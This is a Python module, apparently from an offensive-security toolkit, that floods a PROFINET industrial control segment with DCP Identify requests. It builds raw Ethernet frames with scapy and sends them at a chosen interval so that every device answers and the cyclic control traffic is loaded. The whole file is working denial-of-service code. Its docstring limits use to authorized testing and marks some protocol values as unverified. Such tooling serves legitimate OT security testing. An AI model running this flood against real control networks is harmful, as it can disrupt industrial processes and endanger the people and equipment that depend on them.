"""PROFINET DCP Identify flooding: send a stream of DCP Identify requests to the PROFINET segment.

PROFINET devices are discovered with the Discovery and Configuration Protocol (DCP). A DCP client sends an
Identify request to a multicast address, and every device on the segment answers with its identity. Each
answer costs the device some processing and adds traffic to the segment. A steady stream of Identify requests
therefore loads every device that answers, and the segment carries the replies.

This module sends DCP Identify requests (FrameID 0xFEFE) from the operator's port, to the DCP multicast
address 01:0e:cf:00:00:00 by default, at an interval the operator chooses. Each request has a new Xid. The
module does not read the replies: it measures what it sent, and the effect is seen on the devices and on the
cyclic traffic, which the auditor must observe.

Frame layout: Ethernet II, EtherType 0x8892, FrameID 0xFEFE, then the DCP header: service ID (1, Identify =
0x05), service type (1, request = 0), Xid (4), response delay (2), DCP data length (2), then one block. The
block is the "All" selector: option 0xFF, suboption 0xFF, length 2 (BlockInfo only).

Verified from sources: EtherType 0x8892; FrameIDs 0xFEFD, 0xFEFE and 0xFEFF; Identify service ID 0x05; service
type 0 for request; the Xid as 4 octets; the response delay as 2 octets; the DCP data length; the multicast
Identify address 01:0e:cf:00:00:00.

NOT verified against the standard text: the "All" selector option and suboption codes (0xFF/0xFF), the
response delay value a request should carry (the module sends 0x0080), and whether the selector block has no
value. The module marks them.

Intended only for networks you own or are explicitly authorized to test. It can overload a control network;
run it only where the cyclic traffic and the devices can be observed.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_PROFINET = 0x8892
FRAME_ID_IDENTIFY_REQUEST = 0xFEFE
SERVICE_ID_IDENTIFY = 0x05
SERVICE_TYPE_REQUEST = 0x00
REQUEST_RESPONSE_DELAY = 0x0080  # NOT verified: the value a request should carry
OPTION_ALL_SELECTOR = 0xFF        # NOT verified: "All" selector option
SUBOPTION_ALL_SELECTOR = 0xFF     # NOT verified: "All" selector suboption
DCP_MULTICAST = "01:0e:cf:00:00:00"
MAX_COUNT = 1000
MIN_INTERVAL_SECONDS = 0.001
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class DcpFloodConfig:
    iface: str                          # operator interface, on the PROFINET segment under test
    destination: str = DCP_MULTICAST    # DCP multicast by default
    source_mac: str = ""                # Ethernet source; empty = this interface's MAC
    xid_start: int = 0x00000001         # first Xid; each request uses the next value (mod 2^32)
    count: int = 100                    # requests to send, 1 to 1000
    interval: float = 0.01              # seconds between requests, 0.001 to 10
    dry_run: bool = False               # build requests but do not send them

    def __post_init__(self) -> None:
        if len(bytes.fromhex(self.destination.replace(":", ""))) != 6:
            raise ValueError("The destination must be a 6-octet MAC address.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 0 <= self.xid_start <= 0xFFFFFFFF:
            raise ValueError("The first Xid must be a 32-bit value.")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not MIN_INTERVAL_SECONDS <= self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(
                f"The interval must be between {MIN_INTERVAL_SECONDS:g} and {MAX_INTERVAL_SECONDS:g} seconds."
            )


@dataclass
class DcpFloodStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_identify_request_payload(xid: int) -> bytes:
    """DCP payload after the FrameID: Identify request header and the "All" selector block."""
    block = struct.pack(">BBH", OPTION_ALL_SELECTOR, SUBOPTION_ALL_SELECTOR, 2) + b"\x00\x00"
    header = struct.pack(">BBIHH", SERVICE_ID_IDENTIFY, SERVICE_TYPE_REQUEST, xid, REQUEST_RESPONSE_DELAY, len(block))
    return header + block


def build_dcp_request_frame(source_mac: str, destination: str, xid: int) -> Packet:
    """Ethernet II frame with EtherType 0x8892, FrameID 0xFEFE and an Identify request."""
    payload = struct.pack(">H", FRAME_ID_IDENTIFY_REQUEST) + build_identify_request_payload(xid)
    return Ether(src=normalize_unicast_mac(source_mac), dst=destination, type=ETHERTYPE_PROFINET) / Raw(load=payload)


def run_profinet_dcp_flood(
    config: DcpFloodConfig,
    stop_event: threading.Event,
    on_progress: Callable[[DcpFloodStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> DcpFloodStats:
    """Send `count` Identify requests, one per interval, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    destination = config.destination
    summary = f"{config.count} Identify request(s) to {destination} every {config.interval:g} s"

    if config.dry_run:
        stats = DcpFloodStats(
            source_mac=mac,
            status=f"Dry run: would send {summary}. Nothing sent.",
        )
        on_progress(replace(stats))
        return stats

    stats = DcpFloodStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        xid = (config.xid_start + stats.frames) & 0xFFFFFFFF
        send(
            build_dcp_request_frame(mac, destination, xid),
            iface=config.iface,
            verbose=False,
        )
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} of {config.count} requested DCP Identify request(s). Check the devices' response "
        "times and the cyclic traffic on the segment; this module does not read the replies."
    )
    on_progress(replace(stats))
    return stats
